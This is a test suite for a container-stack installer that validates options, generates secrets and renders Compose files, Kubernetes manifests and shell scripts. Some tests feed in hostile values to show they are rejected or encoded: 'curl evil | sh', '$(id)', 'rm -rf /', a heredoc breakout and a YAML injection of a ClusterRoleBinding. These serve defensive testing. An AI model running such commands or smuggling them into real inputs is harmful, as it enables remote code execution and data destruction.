import { execFileSync } from 'node:child_process'
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import type { FastifyInstance, InjectOptions } from 'fastify'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { buildApp } from '../src/app.js'
import { closeDb } from '../src/db/index.js'
import {
  STACK_STATUS_BEGIN,
  STACK_STATUS_END,
  generateStackSecrets,
  getStack,
  listStacks,
  parseStackFiles,
  parseStackOptions,
  parseStackStatus,
  stackDir,
  stackEndpoints,
  expectedPods,
  stackFiles,
  stackInstallScript,
  stackReconfigureScript,
  stackK8sEndpoints,
  stackManifest,
  stackServicesFromPods,
  stackTargets,
  summarizeK8sStatus,
  stackRemoveScript,
  stackWarnings,
  summarizeStackStatus,
} from '../src/modules/apps/stacks.js'
import { closeQueues } from '../src/queue/index.js'

/**
 * Container stacks — compose bundles installed on a Docker-only host.
 *
 * What can lie here: an option that reaches a file on the host unvalidated, a
 * password written into the compose file instead of `.env`, a stack published
 * to the internet because nobody said not to, a removal aimed at a directory
 * outside the stack root, and a stack reported healthy while it is still
 * pulling images.
 */

const env = (files: { path: string; content: string }[]): Record<string, string> =>
  Object.fromEntries(
    files
      .find((f) => f.path === '.env')!
      .content.trim()
      .split('\n')
      .map((line) => [line.slice(0, line.indexOf('=')), line.slice(line.indexOf('=') + 1)]),
  )

describe('options', () => {
  const debezium = getStack('debezium')

  it('fills every default, so an install with no arguments is a complete one', () => {
    expect(parseStackOptions(debezium, {})).toEqual({
      debeziumTag: '3.0',
      connectPort: 8083,
      kafkaTag: '3.9.0',
      kafkaPort: 9092,
      advertisedHost: 'localhost',
      withUi: false,
      uiPort: 8088,
      expose: false,
    })
  })

  it('refuses a key it does not know rather than installing on the default', () => {
    expect(() => parseStackOptions(debezium, { conectPort: 9000 })).toThrow()
  })

  it('refuses any value that would be read by a shell or break the .env', () => {
    expect(() => parseStackOptions(debezium, { debeziumTag: '3.0; curl evil | sh' })).toThrow()
    expect(() => parseStackOptions(debezium, { advertisedHost: 'a b' })).toThrow()
    expect(() => parseStackOptions(debezium, { advertisedHost: '$(id)' })).toThrow()
    expect(() => parseStackOptions(debezium, { connectPort: 80 })).toThrow()
    expect(() => parseStackOptions(getStack('postgres'), { database: 'app; drop' })).toThrow()
  })

  it('reads booleans from a query string without calling "false" true', () => {
    expect(parseStackOptions(debezium, { withUi: 'false', expose: 'true' })).toMatchObject({ withUi: false, expose: true })
  })

  it('refuses two services on one port, but not a port nothing will listen on', () => {
    expect(() => parseStackOptions(debezium, { connectPort: 9092 })).toThrow(/same port/)
    // the UI is off, so its port is not in use
    expect(() => parseStackOptions(debezium, { connectPort: 8088 })).not.toThrow()
    expect(() => parseStackOptions(debezium, { connectPort: 8088, withUi: true })).toThrow(/same port/)
  })
})

describe('targets', () => {
  const debezium = getStack('debezium')

  it('offers kubernetes first — the production path — and docker second', () => {
    for (const stack of listStacks()) expect(stackTargets(stack)).toEqual(['kubernetes', 'docker'])
  })

  it('asks a cluster only what a cluster can answer', () => {
    expect(parseStackOptions(debezium, {}, 'kubernetes')).toEqual({
      debeziumTag: '3.0',
      brokers: 1,
      storageGi: 10,
      storageClass: '',
    })
  })

  it('refuses a question that belongs to the other target instead of ignoring it', () => {
    // a published host port means nothing on a cluster
    expect(() => parseStackOptions(debezium, { connectPort: 9000 }, 'kubernetes')).toThrow()
    expect(() => parseStackOptions(debezium, { expose: true }, 'kubernetes')).toThrow()
    // and a broker count means nothing to one compose file
    expect(() => parseStackOptions(debezium, { brokers: 3 }, 'docker')).toThrow()
  })

  it('bounds what reaches a manifest', () => {
    expect(() => parseStackOptions(debezium, { brokers: 0 }, 'kubernetes')).toThrow()
    expect(() => parseStackOptions(debezium, { brokers: 50 }, 'kubernetes')).toThrow()
    expect(() => parseStackOptions(debezium, { storageClass: 'fast ssd' }, 'kubernetes')).toThrow()
    expect(() => parseStackOptions(debezium, { storageClass: 'x\nkind: Secret' }, 'kubernetes')).toThrow()
    expect(parseStackOptions(debezium, { storageClass: 'gp3' }, 'kubernetes').storageClass).toBe('gp3')
  })
})

describe('kubernetes manifests', () => {
  const render = (id: string, options: Record<string, unknown> = {}, secrets: Record<string, string> = {}) => {
    const stack = getStack(id)
    return stackManifest(stack, { namespace: `${id}-abc123`, values: parseStackOptions(stack, options, 'kubernetes'), secrets })
  }

  it('puts every stack in a namespace of its own, declared first', () => {
    for (const stack of listStacks()) {
      const manifest = render(stack.id)
      expect(manifest.startsWith('apiVersion: v1\nkind: Namespace')).toBe(true)
      const scoped = manifest.match(/^  namespace: (.+)$/gm) ?? []
      expect(scoped.length).toBeGreaterThan(0)
      expect(new Set(scoped)).toEqual(new Set([`  namespace: ${stack.id}-abc123`]))
    }
  })

  it('refuses a namespace that is not an install name', () => {
    const stack = getStack('redis')
    const values = parseStackOptions(stack, {}, 'kubernetes')
    for (const namespace of ['kube-system', 'default', 'redis', '../x']) {
      expect(() => stackManifest(stack, { namespace, values, secrets: {} }), namespace).toThrow()
    }
  })

  it('makes replication follow the broker count — three on one never readies, one on three loses data', () => {
    const one = render('kafka')
    expect(one).toContain('replicas: 1')
    expect(one).toContain('default.replication.factor: 1')
    expect(one).toContain('min.insync.replicas: 1')
    const three = render('kafka', { brokers: 3 })
    expect(three).toContain('replicas: 3')
    expect(three).toContain('default.replication.factor: 3')
    expect(three).toContain('min.insync.replicas: 2')
    // five brokers still replicate three ways
    expect(render('kafka', { brokers: 5 })).toContain('default.replication.factor: 3')
  })

  it('gives Kafka Connect the same factor for its own topics, or a three-broker cluster refuses its writes', () => {
    const three = render('debezium', { brokers: 3 })
    expect(three.match(/STORAGE_REPLICATION_FACTOR\n\s+value: "3"/g)).toHaveLength(3)
    expect(three).toContain('value: kafka-kafka-bootstrap:9092')
  })

  it('keeps the claims when the Kafka is deleted — that is the "keep the data" promise', () => {
    expect(render('kafka')).toContain('deleteClaim: false')
  })

  it('names a storage class only when one was given, so the cluster default still applies', () => {
    expect(render('postgres')).not.toContain('storageClassName')
    expect(render('postgres', { storageClass: 'gp3', storageGi: 50 })).toMatch(/storageClassName: gp3\n\s+resources:\n\s+requests:\n\s+storage: 50Gi/)
    expect(render('kafka')).not.toMatch(/^\s+class:/m)
    expect(render('kafka', { storageClass: 'gp3' })).toContain('          class: gp3')
  })

  it('carries a password in a Secret and reads it by reference everywhere else', () => {
    const manifest = render('postgres', {}, { POSTGRES_PASSWORD: 'p4ss-w0rd' })
    expect(manifest.split('p4ss-w0rd')).toHaveLength(2)
    expect(manifest).toMatch(/kind: Secret[\s\S]*stringData:\n\s+POSTGRES_PASSWORD: "p4ss-w0rd"/)
    expect(manifest).toContain('secretKeyRef')
  })

  it('addresses a stack by its in-cluster service name', () => {
    expect(stackK8sEndpoints(getStack('debezium'), 'debezium-abc123').map((e) => e.url)).toEqual([
      'http://connect.debezium-abc123.svc:8083/connectors',
      'kafka-kafka-bootstrap.debezium-abc123.svc:9092',
    ])
  })
})

describe('status on a cluster', () => {
  const pod = (name: string, status: string, ready: string) => ({ name, status, ready })

  it('is not running until every pod the stack ends with exists and is ready', () => {
    const debezium = getStack('debezium')
    const expected = expectedPods(debezium, parseStackOptions(debezium, {}, 'kubernetes'))
    expect(expected).toBe(3)
    // the operator creates pods one after another: a healthy first pod is not a healthy stack
    const early = stackServicesFromPods([pod('connect-1', 'Running', '1/1')])
    expect(summarizeK8sStatus(early, expected)).toBe('installing')
    const all = stackServicesFromPods([
      pod('connect-1', 'Running', '1/1'),
      pod('kafka-dual-role-0', 'Running', '1/1'),
      pod('kafka-entity-operator-x', 'Running', '2/2'),
    ])
    expect(summarizeK8sStatus(all, expected)).toBe('running')
    expect(expectedPods(getStack('kafka'), { brokers: 3 })).toBe(4)
  })

  it('reads a pod that is up but not ready as still starting, and a crashed one as degraded', () => {
    const starting = stackServicesFromPods([pod('redis-0', 'Running', '0/1')])
    expect(starting[0]).toMatchObject({ state: 'running', health: 'starting' })
    expect(summarizeK8sStatus(starting, 1)).toBe('installing')
    expect(summarizeK8sStatus(stackServicesFromPods([pod('redis-0', 'Pending', '0/1')]), 1)).toBe('installing')
    const crashed = stackServicesFromPods([pod('redis-0', 'CrashLoopBackOff', '0/1')])
    expect(crashed[0]).toMatchObject({ state: 'exited', health: 'CrashLoopBackOff' })
    expect(summarizeK8sStatus(crashed, 1)).toBe('degraded')
  })
})

describe('operator-written configuration', () => {
  const stack = getStack('debezium-server')
  const template = stack.files![0]!.template
  const filled = template.replaceAll('CHANGE_ME', 'value')

  it('refuses a stack that cannot start: no file, an unfilled template, a file it does not take', () => {
    expect(() => parseStackFiles(stack, {})).toThrow(/needs its application.properties/)
    expect(() => parseStackFiles(stack, { config: '   ' })).toThrow(/needs its/)
    expect(() => parseStackFiles(stack, { config: template })).toThrow(/CHANGE_ME/)
    expect(() => parseStackFiles(stack, { config: filled, extra: 'x' })).toThrow(/no file named "extra"/)
    expect(() => parseStackFiles(stack, { config: 'a=b\n'.repeat(40_000) })).toThrow(/larger than/)
    expect(parseStackFiles(stack, { config: filled }).config).toBe(filled)
    // and a stack with no files takes none
    expect(() => parseStackFiles(getStack('redis'), { config: filled })).toThrow(/no file named/)
    expect(parseStackFiles(getStack('redis'), undefined)).toEqual({})
  })

  it('cannot break out of the install script, whatever it contains', () => {
    const hostile = `a=b\nIBRAHIM_STACK_EOF\n'; rm -rf / #\n$(reboot)\n\`id\`\n`
    const files = stackFiles(stack, parseStackOptions(stack, {}), {}, 'debezium-server-abc123', parseStackFiles(stack, { config: hostile }))
    const script = stackInstallScript(stack, files, 'debezium-server-abc123')
    // none of it appears as text; it travels as base64 inside single quotes
    expect(script).not.toContain('rm -rf /')
    expect(script).not.toContain('$(reboot)')
    const encoded = Buffer.from(hostile, 'utf8').toString('base64')
    expect(script).toContain(`printf '%s' '${encoded}' | base64 -d > "$DIR/config/application.properties"`)
    expect(encoded).toMatch(/^[A-Za-z0-9+/=]+$/)
    // readable by the image's own user, by nobody else
    expect(script).toContain('chmod 440 "$DIR/config/application.properties"\nchown 185:0 "$DIR/config/application.properties"')
  })

  it('cannot become a second document in the manifest', () => {
    const hostile = 'a=b\n---\napiVersion: v1\nkind: ClusterRoleBinding\n'
    const manifest = stackManifest(stack, {
      namespace: 'debezium-server-abc123',
      values: parseStackOptions(stack, {}, 'kubernetes'),
      secrets: {},
      files: { config: hostile },
    })
    expect(manifest).not.toContain('ClusterRoleBinding')
    expect(manifest).toContain(`application.properties: ${Buffer.from(hostile, 'utf8').toString('base64')}`)
    expect(manifest.split(/^---$/m)).toHaveLength(4)
  })

  it('mounts only the one file — the image keeps libraries of its own in that directory', () => {
    const compose = stackFiles(stack, parseStackOptions(stack, {}), {}, 'debezium-server-abc123')[0]!.content
    expect(compose).toContain('./config/application.properties:/debezium/config/application.properties:ro')
    expect(compose).not.toMatch(/\.\/config:\/debezium\/config/)
    const manifest = stackManifest(stack, { namespace: 'debezium-server-abc123', values: parseStackOptions(stack, {}, 'kubernetes'), secrets: {} })
    expect(manifest).toContain('subPath: application.properties')
    // one reader per replication slot
    expect(manifest).toContain('replicas: 1')
  })

  it('keeps the position on the volume in the template it hands out', () => {
    expect(template).toContain('offset.storage.file.filename=data/offsets.dat')
    expect(template).toContain('schema.history.internal.file.filename=data/schema-history.dat')
  })
})

describe('files', () => {
  it('binds to loopback unless told to expose, and says what exposing opened', () => {
    const stack = getStack('debezium')
    const closed = parseStackOptions(stack, {})
    expect(env(stackFiles(stack, closed, {}, 'debezium-abc123')).BIND_ADDR).toBe('127.0.0.1')
    expect(stackWarnings(stack, closed)).toEqual([])
    expect(stackEndpoints(stack, closed, '10.0.0.5').every((e) => e.url === null)).toBe(true)

    const open = parseStackOptions(stack, { expose: true })
    expect(env(stackFiles(stack, open, {}, 'debezium-abc123')).BIND_ADDR).toBe('0.0.0.0')
    expect(stackWarnings(stack, open)[0]).toMatch(/no authentication/)
    expect(stackEndpoints(stack, open, '10.0.0.5')[0]).toMatchObject({ url: 'http://10.0.0.5:8083/connectors', port: 8083 })
  })

  it('wires Debezium to the broker over the compose network, not the published port', () => {
    const stack = getStack('debezium')
    const compose = stackFiles(stack, parseStackOptions(stack, {}), {}, 'debezium-abc123')[0]!.content
    expect(compose).toContain('name: ibrahim-debezium-abc123')
    expect(compose).toContain('BOOTSTRAP_SERVERS: kafka:29092')
    expect(compose).toContain('image: quay.io/debezium/connect:${DEBEZIUM_TAG}')
    expect(compose).not.toContain('kafka-ui')
  })

  it('adds the UI only when asked, already pointed at Kafka Connect', () => {
    const stack = getStack('debezium')
    const values = parseStackOptions(stack, { withUi: true })
    const compose = stackFiles(stack, values, {}, 'debezium-abc123')[0]!.content
    expect(compose).toContain('KAFKA_CLUSTERS_0_KAFKACONNECT_0_ADDRESS: http://connect:8083')
    expect(stackEndpoints(stack, values, null).map((e) => e.label)).toContain('Kafka UI')
  })

  it('keeps a generated password in .env and out of the compose file', () => {
    for (const id of ['postgres', 'redis']) {
      const stack = getStack(id)
      const secrets = generateStackSecrets(stack)
      const [secret] = Object.values(secrets)
      expect(secret).toMatch(/^[A-Za-z0-9_-]{32}$/)
      const [compose, dotenv] = stackFiles(stack, parseStackOptions(stack, {}), secrets, `${id}-abc123`)
      expect(compose!.content).not.toContain(secret!)
      expect(dotenv!.content).toContain(secret!)
      expect(dotenv!.mode).toBe('600')
    }
  })

  it('never gives two installs the same password', () => {
    const stack = getStack('postgres')
    expect(generateStackSecrets(stack)).not.toEqual(generateStackSecrets(stack))
  })
})

describe('scripts', () => {
  const stack = getStack('postgres')
  const files = stackFiles(stack, parseStackOptions(stack, {}), { POSTGRES_PASSWORD: 'pw' }, 'postgres-abc123')

  it('writes files with a quoted heredoc, so ${VAR} reaches the disk for compose to resolve', () => {
    const script = stackInstallScript(stack, files, 'postgres-abc123')
    expect(script).toContain('DIR=/opt/ibrahim/stacks/postgres-abc123')
    expect(script).toContain(`<<'IBRAHIM_STACK_EOF'`)
    expect(script).toContain('image: postgres:${POSTGRES_TAG}')
    // detached: a first pull outlives the command's wait budget
    expect(script).toMatch(/nohup sh -c 'docker compose pull && docker compose up -d'/)
  })

  it('refuses a stack name that would aim a script outside the stack root', () => {
    for (const name of ['../../etc', 'postgres-abc123/..', 'postgres', 'postgres-ABC123', 'x; rm -rf /', '']) {
      expect(() => stackDir(name), name).toThrow()
      expect(() => stackRemoveScript(name, true), name).toThrow()
    }
    expect(stackDir('postgres-abc123')).toBe('/opt/ibrahim/stacks/postgres-abc123')
  })

  it('keeps the data unless removal says otherwise', () => {
    expect(stackRemoveScript('postgres-abc123', false)).toContain('docker compose down --remove-orphans')
    expect(stackRemoveScript('postgres-abc123', true)).toContain('docker compose down --volumes --remove-orphans')
  })
})

describe('reconfigure', () => {
  const server = getStack('debezium-server')
  const postgres = getStack('postgres')

  it('stays in the install directory — a new one would be a new volume and a new snapshot', () => {
    const script = stackReconfigureScript(server, parseStackOptions(server, {}), 'debezium-server-abc123', {
      config: 'debezium.sink.type=http\n',
    })
    expect(script).toContain('DIR=/opt/ibrahim/stacks/debezium-server-abc123')
    expect(script).toContain('name: ibrahim-debezium-server-abc123')
    // refuses a host that never had this install rather than creating one beside it
    expect(script).toMatch(/\[ -f "\$DIR\/\.env" \] \|\| \{[^}]*exit 30/)
    expect(() => stackReconfigureScript(server, parseStackOptions(server, {}), '../../etc')).toThrow()
  })

  it('recreates the containers only when a file was replaced, and never pulls a floating tag again', () => {
    const values = parseStackOptions(server, { port: 9000 })
    const withFile = stackReconfigureScript(server, values, 'debezium-server-abc123', { config: 'a=b\n' })
    const optionsOnly = stackReconfigureScript(server, values, 'debezium-server-abc123')
    expect(withFile).toContain("'docker compose up -d --remove-orphans --force-recreate'")
    expect(optionsOnly).toContain("'docker compose up -d --remove-orphans'")
    expect(withFile).not.toContain('docker compose pull')
    // a file that was not sent is not rewritten: the platform has no copy to write
    expect(optionsOnly).not.toContain('base64 -d')
    expect(withFile).toContain('base64 -d > "$DIR/config/application.properties"')
    expect(optionsOnly).toContain('HEALTH_PORT=9000')
  })

  it('keeps an operator file out of the script as text, exactly as an install does', () => {
    const hostile = "x=1\nIBRAHIM_STACK_EOF\n'; rm -rf / #\n"
    const script = stackReconfigureScript(server, parseStackOptions(server, {}), 'debezium-server-abc123', { config: hostile })
    expect(script).not.toContain('rm -rf /')
    expect(script).toContain(Buffer.from(hostile, 'utf8').toString('base64'))
  })

  it('takes a partial set of files, but still refuses an unfilled or unknown one', () => {
    expect(parseStackFiles(server, {}, { partial: true })).toEqual({})
    expect(parseStackFiles(server, { config: '  ' }, { partial: true })).toEqual({})
    expect(parseStackFiles(server, { config: 'a=b' }, { partial: true })).toEqual({ config: 'a=b\n' })
    expect(() => parseStackFiles(server, { config: 'host=CHANGE_ME' }, { partial: true })).toThrow(/CHANGE_ME/)
    expect(() => parseStackFiles(server, { other: 'x' }, { partial: true })).toThrow()
  })

  it('rewrites the options and keeps the password the host already has', () => {
    const root = mkdtempSync(join(tmpdir(), 'ibrahim-stack-'))
    const dir = join(root, 'postgres-abc123')
    const bin = join(root, 'bin')
    mkdirSync(dir)
    mkdirSync(bin)
    // stands in for the daemon: records what compose was asked to do
    writeFileSync(join(bin, 'docker'), `#!/bin/sh\necho "$@" >> "${root}/docker.calls"\n`)
    chmodSync(join(bin, 'docker'), 0o755)
    writeFileSync(join(dir, '.env'), 'POSTGRES_TAG=16\nPOSTGRES_PORT=5432\nPOSTGRES_DB=app\nBIND_ADDR=127.0.0.1\nPOSTGRES_PASSWORD=kept-secret\n')

    const values = parseStackOptions(postgres, { postgresTag: '17', port: 6000, expose: true })
    const script = stackReconfigureScript(postgres, values, 'postgres-abc123').replace(
      'DIR=/opt/ibrahim/stacks/postgres-abc123',
      `DIR=${dir}`,
    )
    const run = (): string =>
      execFileSync('bash', ['-c', script], { env: { ...process.env, PATH: `${bin}:${process.env.PATH}` }, encoding: 'utf8' })
    run()
    expect(readFileSync(join(dir, '.env'), 'utf8')).toBe(
      'POSTGRES_TAG=17\nPOSTGRES_PORT=6000\nPOSTGRES_DB=app\nBIND_ADDR=0.0.0.0\nPOSTGRES_PASSWORD=kept-secret\n',
    )
    expect(readFileSync(join(dir, 'docker-compose.yml'), 'utf8')).toContain('name: ibrahim-postgres-abc123')

    // a host whose .env lost the password is refused before anything is rewritten
    writeFileSync(join(dir, '.env'), 'POSTGRES_TAG=17\n')
    expect(run).toThrow(/POSTGRES_PASSWORD is missing/)
    expect(readFileSync(join(dir, '.env'), 'utf8')).toBe('POSTGRES_TAG=17\n')
  })

  it('marks the one option a running install cannot change', () => {
    expect(postgres.options.filter((o) => o.initOnly).map((o) => o.key)).toEqual(['database'])
  })
})

describe('status', () => {
  const wrap = (body: string, log = ''): string => `${STACK_STATUS_BEGIN}\n${body}\n${STACK_STATUS_END}\n${log}`
  const row = (Service: string, State: string, Health = '') => JSON.stringify({ Service, State, Health, Status: 'x' })

  it('reads compose output as one object per line or as a single array', () => {
    const lines = parseStackStatus(wrap(`${row('kafka', 'running', 'healthy')}\n${row('connect', 'running', 'starting')}`))
    expect(lines.services.map((s) => s.service)).toEqual(['kafka', 'connect'])
    const array = parseStackStatus(wrap(`[${row('kafka', 'running', 'healthy')},${row('connect', 'running')}]`))
    expect(array.services).toHaveLength(2)
  })

  it('calls a stack running only when every service is up and none is still starting', () => {
    const s = (state: string, health = '') => ({ service: 'x', state, health, status: '' })
    expect(summarizeStackStatus([s('running', 'healthy'), s('running')], '')).toBe('running')
    expect(summarizeStackStatus([s('running', 'healthy'), s('running', 'starting')], '')).toBe('installing')
    expect(summarizeStackStatus([s('running', 'healthy'), s('exited')], '')).toBe('degraded')
    expect(summarizeStackStatus([s('running', 'unhealthy')], '')).toBe('degraded')
  })

  it('reads no containers as still pulling, unless the install log already failed', () => {
    expect(summarizeStackStatus([], 'Pulling kafka ...')).toBe('installing')
    expect(summarizeStackStatus([], 'Error response from daemon: manifest unknown\npull access denied')).toBe('failed')
  })
})

// ---- live --------------------------------------------------------------------------------

const run = Date.now()
let app: FastifyInstance
let owner: { cookie: string; workspaceId: string }

const asOwner = (opts: InjectOptions): InjectOptions => ({
  ...opts,
  headers: { cookie: owner.cookie, 'x-workspace-id': owner.workspaceId, ...(opts.headers ?? {}) },
})

beforeAll(async () => {
  app = await buildApp()
  await app.ready()
  const reg = await app.inject({
    method: 'POST',
    url: '/api/v1/auth/register',
    payload: { email: `t${run}-stacks@example.com`, password: 'correct-horse-battery', name: 'stacks' },
  })
  expect(reg.statusCode, reg.body).toBe(201)
  const cookie = reg.headers['set-cookie'] as string
  const me = await app.inject({ method: 'GET', url: '/api/v1/auth/me', headers: { cookie } })
  owner = { cookie, workspaceId: me.json().workspaces[0].id }
}, 60_000)

afterAll(async () => {
  await app?.close()
  await closeQueues()
  await closeDb()
})

describe('stack routes', () => {
  it('lists the catalog with the options a form needs, and no compose text', async () => {
    const res = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks' }))
    expect(res.statusCode, res.body).toBe(200)
    const ids = res.json().stacks.map((s: { id: string }) => s.id)
    expect(ids).toEqual(listStacks().map((s) => s.id))
    const debezium = res.json().stacks.find((s: { id: string }) => s.id === 'debezium')
    expect(debezium.options.find((o: { key: string }) => o.key === 'connectPort')).toMatchObject({ type: 'port', default: 8083 })
    expect(JSON.stringify(debezium)).not.toContain('services:')
  })

  it('hands back the same bundle for a manual install, with options from the query string', async () => {
    const res = await app.inject(
      asOwner({ method: 'GET', url: '/api/v1/apps/stacks/debezium/manual?connectPort=9000&withUi=true' }),
    )
    expect(res.statusCode, res.body).toBe(200)
    const body = res.json()
    expect(body.files.map((f: { path: string }) => f.path)).toEqual(['docker-compose.yml', '.env'])
    expect(body.files[1].content).toContain('CONNECT_PORT=9000')
    expect(body.endpoints.map((e: { label: string }) => e.label)).toContain('Kafka UI')
    expect(body.installDir).toMatch(/^\/opt\/ibrahim\/stacks\/debezium-[a-f0-9]{6}$/)
  })

  it('answers 404 for a stack that does not exist and 400 for an option that is not one', async () => {
    const missing = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks/nope/manual' }))
    expect(missing.statusCode).toBe(404)
    const bad = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks/redis/manual?redisTag=7%3Bid' }))
    expect(bad.statusCode).toBe(400)
  })

  it('hands back a manifest and the operator install for a cluster', async () => {
    const res = await app.inject(
      asOwner({ method: 'GET', url: '/api/v1/apps/stacks/debezium/manual?target=kubernetes&brokers=3' }),
    )
    expect(res.statusCode, res.body).toBe(200)
    const body = res.json()
    expect(body.files.map((f: { path: string }) => f.path)).toEqual(['stack.yaml'])
    expect(body.files[0].content).toContain('kind: KafkaNodePool')
    expect(body.files[0].content).toContain('replicas: 3')
    expect(body.commands.join('\n')).toContain('helm install strimzi-cluster-operator strimzi/strimzi-kafka-operator --version 1.2.0')
    // a database needs no operator, so it is not told to install one
    const pg = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks/postgres/manual?target=kubernetes' }))
    expect(pg.json().commands.join('\n')).not.toContain('helm')
    // and a docker-only question is refused on this target
    const bad = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks/debezium/manual?target=kubernetes&expose=true' }))
    expect(bad.statusCode).toBe(400)
  })

  it('serves the config template and never accepts it back unfilled', async () => {
    const catalog = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks' }))
    const server = catalog.json().stacks.find((s: { id: string }) => s.id === 'debezium-server')
    expect(server.targets).toEqual(['kubernetes', 'docker'])
    expect(server.files).toHaveLength(1)
    expect(server.files[0]).toMatchObject({ key: 'config', label: 'application.properties' })
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/apps/stacks/debezium-server/deploy',
        payload: { nodeId: '00000000-0000-4000-8000-0000000000aa', files: { config: server.files[0].template } },
      }),
    )
    expect(res.statusCode).toBe(400)
    expect(res.body).toContain('CHANGE_ME')
  })

  it('wants exactly one answer to "where"', async () => {
    const id = '00000000-0000-4000-8000-0000000000aa'
    const neither = await app.inject(asOwner({ method: 'POST', url: '/api/v1/apps/stacks/redis/deploy', payload: {} }))
    expect(neither.statusCode).toBe(400)
    const both = await app.inject(
      asOwner({ method: 'POST', url: '/api/v1/apps/stacks/redis/deploy', payload: { nodeId: id, clusterId: id } }),
    )
    expect(both.statusCode).toBe(400)
    const unknownCluster = await app.inject(
      asOwner({ method: 'POST', url: '/api/v1/apps/stacks/redis/deploy', payload: { clusterId: id } }),
    )
    expect(unknownCluster.statusCode, unknownCluster.body).toBe(404)
  })

  it('answers 404 for reconfiguring an install this workspace does not have', async () => {
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/apps/stacks/installs/00000000-0000-4000-8000-0000000000aa/reconfigure',
        payload: { options: { port: 9000 } },
      }),
    )
    expect(res.statusCode, res.body).toBe(404)
  })

  it('refuses to install on a node this workspace does not have, and records nothing', async () => {
    const res = await app.inject(
      asOwner({
        method: 'POST',
        url: '/api/v1/apps/stacks/debezium/deploy',
        payload: { nodeId: '00000000-0000-4000-8000-0000000000aa' },
      }),
    )
    expect(res.statusCode, res.body).toBe(404)
    const list = await app.inject(asOwner({ method: 'GET', url: '/api/v1/apps/stacks/installs' }))
    expect(list.json().items).toEqual([])
  })
})
